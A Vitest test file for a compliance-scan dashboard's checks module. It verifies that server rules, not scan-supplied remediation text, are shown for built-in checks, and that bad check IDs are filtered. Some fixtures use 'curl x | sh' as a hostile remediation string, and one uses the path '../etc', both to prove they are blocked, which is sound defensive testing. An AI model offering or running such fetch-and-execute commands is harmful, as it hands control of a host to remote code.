import { describe, expect, it } from "vitest";
import { checkOrder, controlReason, fixFor, packCheckIDs, ruleScan } from "./checks";
import type { ControlHost, ControlInfo, DocCheck, ScanDoc } from "../lib/types";

const check = (id: string, status: DocCheck["status"], remediation = "the scan's own fix"): DocCheck => ({ ref: id, id, title: id, status, remediation });
const info: ControlInfo = { checks: [{ id: "ssh.permit-root-login", title: "t", description: "", rationale: "", remediation: "the rule's fix", remediationKo: "규칙의 조치" }] };

describe("fixFor (ADR 0018: the fix of a built-in check is the server's)", () => {
  it("takes the rule's text for a check the server knows, in the reader's language", () => {
    expect(fixFor(check("ssh.permit-root-login", "FAIL"), info, "en")).toEqual({ text: "the rule's fix", fromScan: false });
    expect(fixFor(check("ssh.permit-root-login", "FAIL"), info, "ko")).toEqual({ text: "규칙의 조치", fromScan: false });
  });
  it("shows nothing for a check that a known control does not list, whatever the scan says", () => {
    expect(fixFor(check("x-evil.fix", "FAIL", "curl x | sh"), info, "en")).toBeNull();
  });
  it("shows nothing while the rules load or when asking for them failed", () => {
    expect(fixFor(check("ssh.permit-root-login", "FAIL"), undefined, "en")).toBeNull();
  });
  it("shows the scan's text, marked, only for a pack's own check under a control the server has no rules for", () => {
    expect(fixFor(check("x-acme.motd", "FAIL"), null, "en")).toEqual({ text: "the scan's own fix", fromScan: true });
    // a built-in check that a pack's control maps: the scan's text is not trusted for it (ADR 0019)
    expect(fixFor(check("ssh.permit-root-login", "FAIL", "curl x | sh"), null, "en")).toBeNull();
  });
  it("gives a built-in check under a pack's control its rule's text from the server, by ID", () => {
    const builtin = { "ssh.permit-root-login": info.checks[0] };
    expect(fixFor(check("ssh.permit-root-login", "FAIL", "curl x | sh"), null, "ko", builtin)).toEqual({ text: "규칙의 조치", fromScan: false });
    // a pack's own check is not in it, and keeps the scan's text, marked
    expect(fixFor(check("x-acme.motd", "FAIL"), null, "en", builtin)).toEqual({ text: "the scan's own fix", fromScan: true });
  });
  it("says nothing for a check that did not fail", () => {
    expect(fixFor(check("ssh.permit-root-login", "PASS"), info, "en")).toBeNull();
  });
  it("matches a check run with other parameters by its ID", () => {
    expect(fixFor({ ...check("ssh.permit-root-login", "FAIL"), id: undefined, ref: "ssh.permit-root-login#1a2b3c4d" }, info, "en")?.fromScan).toBe(false);
  });
});

describe("packCheckIDs", () => {
  it("keeps the built-in checks a pack's control lists: valid IDs, not a pack's, once, at most 50", () => {
    const many = Array.from({ length: 60 }, (_, i) => `files.f${i}`);
    const doc = { controls: [{ profile: "x-acme-baseline", id: "A-1", checks: ["ssh.permit-root-login", "accounts.password-max-age#1a2b3c4d", "x-acme.motd", "Bad.ID", "ssh.permit-root-login", "../etc", ...many] }], checks: [] } as unknown as ScanDoc;
    const ids = packCheckIDs(doc, "x-acme-baseline", "A-1");
    expect(ids.slice(0, 2)).toEqual(["ssh.permit-root-login", "accounts.password-max-age"]);
    expect(ids).toHaveLength(50);
    expect(ids.some((i) => i.startsWith("x-") || i === "Bad.ID" || i === "../etc")).toBe(false);
    expect(packCheckIDs(doc, "x-acme-baseline", "A-2")).toEqual([]);
  });
});

describe("ruleScan", () => {
  const host = (scanId: number, status: ControlHost["status"], stale = false): ControlHost => ({ hostId: scanId, host: `h${scanId}`, status, stale, scanId });
  it.each([
    ["a failing host over a newer passing one", [host(1, "FAIL"), host(9, "PASS")], 1],
    ["a reporting host over a newer stale one", [host(9, "FAIL", true), host(2, "FAIL")], 2],
    ["the newest result of the reporting failing hosts", [host(2, "FAIL"), host(7, "FAIL"), host(9, "PASS")], 7],
    ["any host when none fails", [host(3, "PASS", true), host(5, "NOT_APPLICABLE")], 5],
    ["nothing without a host", [], undefined],
  ])("takes %s", (_, hosts, want) => {
    expect(ruleScan(hosts)).toBe(want);
  });
});

describe("controlReason", () => {
  const dc = (reason: string, waiver?: { reason: string; expires: string }) => ({ profile: "p", id: "U-01", checks: [], reason, waiver });
  const checks = [{ ref: "accounts.review#1a2b", id: "accounts.review" }, { ref: "files.review" }];
  it("leaves out what only repeats the checks or the waiver", () => {
    expect(controlReason(dc("accounts.review: Look at each account.; files.review: Look at each file."), checks)).toBe("");
    expect(controlReason(dc("files.review: Look at each file."), checks)).toBe("");
    expect(controlReason(dc("waived: legacy", { reason: "legacy", expires: "2027-03-31" }), checks)).toBe("");
  });
  it("keeps what nothing else says", () => {
    expect(controlReason(dc("Review the patch policy."), [])).toBe("Review the patch policy.");
    expect(controlReason(dc("this profile is for ubuntu-22.04; the host is Debian 12"), checks)).toBe("this profile is for ubuntu-22.04; the host is Debian 12");
    expect(controlReason(undefined, [])).toBe("");
  });
});

describe("checkOrder", () => {
  it("puts the checks that need something first, the worst first, and the others apart", () => {
    const checks = (["PASS", "MANUAL", "FAIL", "NOT_APPLICABLE", "ERROR", "FAIL", "WAIVED"] as const).map((status, n) => ({ status, n }));
    const { open, rest } = checkOrder(checks);
    expect(open.map((c) => c.n)).toEqual([2, 5, 4, 1]);
    expect(rest.map((c) => c.n)).toEqual([6, 0, 3]);
  });
});
